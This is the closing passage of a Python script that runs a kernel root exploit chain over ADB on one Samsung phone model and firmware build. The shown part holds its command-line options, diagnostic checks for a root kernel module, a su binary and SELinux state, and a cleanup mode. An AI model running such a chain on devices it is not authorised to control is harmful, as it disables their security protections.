    ok("ROOT OK")
    return 0


def main(argv=None):
    parser = argparse.ArgumentParser(
        description="Automate the SM-G990U3 (G990U3UESOIZK2) 5.4 root chain over ADB."
    )
    parser.add_argument(
        "mode",
        nargs="?",
        choices=["run", "doctor", "cleanup"],
        default="run",
        help="run (default), doctor (diagnose) or cleanup (remove PC chain artifacts)",
    )
    parser.add_argument("--cleanup", action="store_true", help="alias for mode 'cleanup'")
    parser.add_argument("--serial", help="ADB serial (required if multiple devices are connected)")
    parser.add_argument("--adb-path", help="path to adb binary (default: adb in PATH)")
    parser.add_argument("--dry-run", action="store_true", help="print commands without executing them")
    parser.add_argument("--verbose", "-v", action="store_true", help="show every adb command and output")
    parser.add_argument("--force", action="store_true", help="bypass device/preflight mismatches")
    parser.add_argument(
        "--skip-verify-checker",
        action="store_true",
        help="do not launch Root Checker apps (manual verification)",
    )
    args = parser.parse_args(argv)
    if args.cleanup:
        if args.mode == "doctor":
            parser.error("--cleanup cannot be combined with doctor")
        args.mode = "cleanup"

    try:
        if args.mode == "doctor":
            if args.dry_run:
                emit("[*] DRY-RUN doctor commands (read-only):")
                q = "adb -s %s" % (args.serial or "<serial>")
                for cmd in (
                    "adb devices -l",
                    "%s shell getprop ro.build.fingerprint" % q,
                    "%s shell getprop ro.build.version.security_patch" % q,
                    "%s shell getenforce" % q,
                    "%s shell ls -la /data/local/tmp" % q,
                    "%s shell cat /proc/modules | grep mod_kdp_root" % q,
                    "%s shell ls -la /system/bin/su" % q,
                    "%s shell ps -A | grep -E 'su_daemon|shizuku'" % q,
                ):
                    emit(cmd)
                return 0
            adb_path = find_adb(args.adb_path)
            return doctor_command(adb_path, args.serial, args.verbose)

        if args.mode == "cleanup":
            if args.dry_run:
                root_cmd, shell_cmd = cleanup_shell_commands()
                emit("[*] DRY-RUN cleanup (nothing executed)")
                emit("adb -s %s shell '/system/bin/su -c %s'" % (args.serial or "<serial>", shlex.quote(root_cmd)))
                emit("adb -s %s shell %s" % (args.serial or "<serial>", shlex.quote(shell_cmd)))
                emit("# reboot is required afterwards to clear module/root creds/Permissive")
                return 0
            adb_path = find_adb(args.adb_path)
            serial = detect_device(adb_path, args.serial, verbose=args.verbose)
            log_path = LOG_DIR / ("cleanup_%s.log" % now_stamp())
            logger = Logger(log_path, args.verbose)
            adb = ADB(adb_path, serial, logger=logger, verbose=args.verbose)
            rc = run_cleanup(adb, args, logger)
            emit("Log: %s" % log_path.relative_to(BASE_DIR))
            logger.close()
            return rc

        return run_chain(args)
    except StepError as exc:
        emit("FAIL: %s" % exc, "31", stream=sys.stderr)
        return 1
    except KeyboardInterrupt:
        emit("Interrupted by user", "31", stream=sys.stderr)
        return 130


if __name__ == "__main__":
    sys.exit(main())
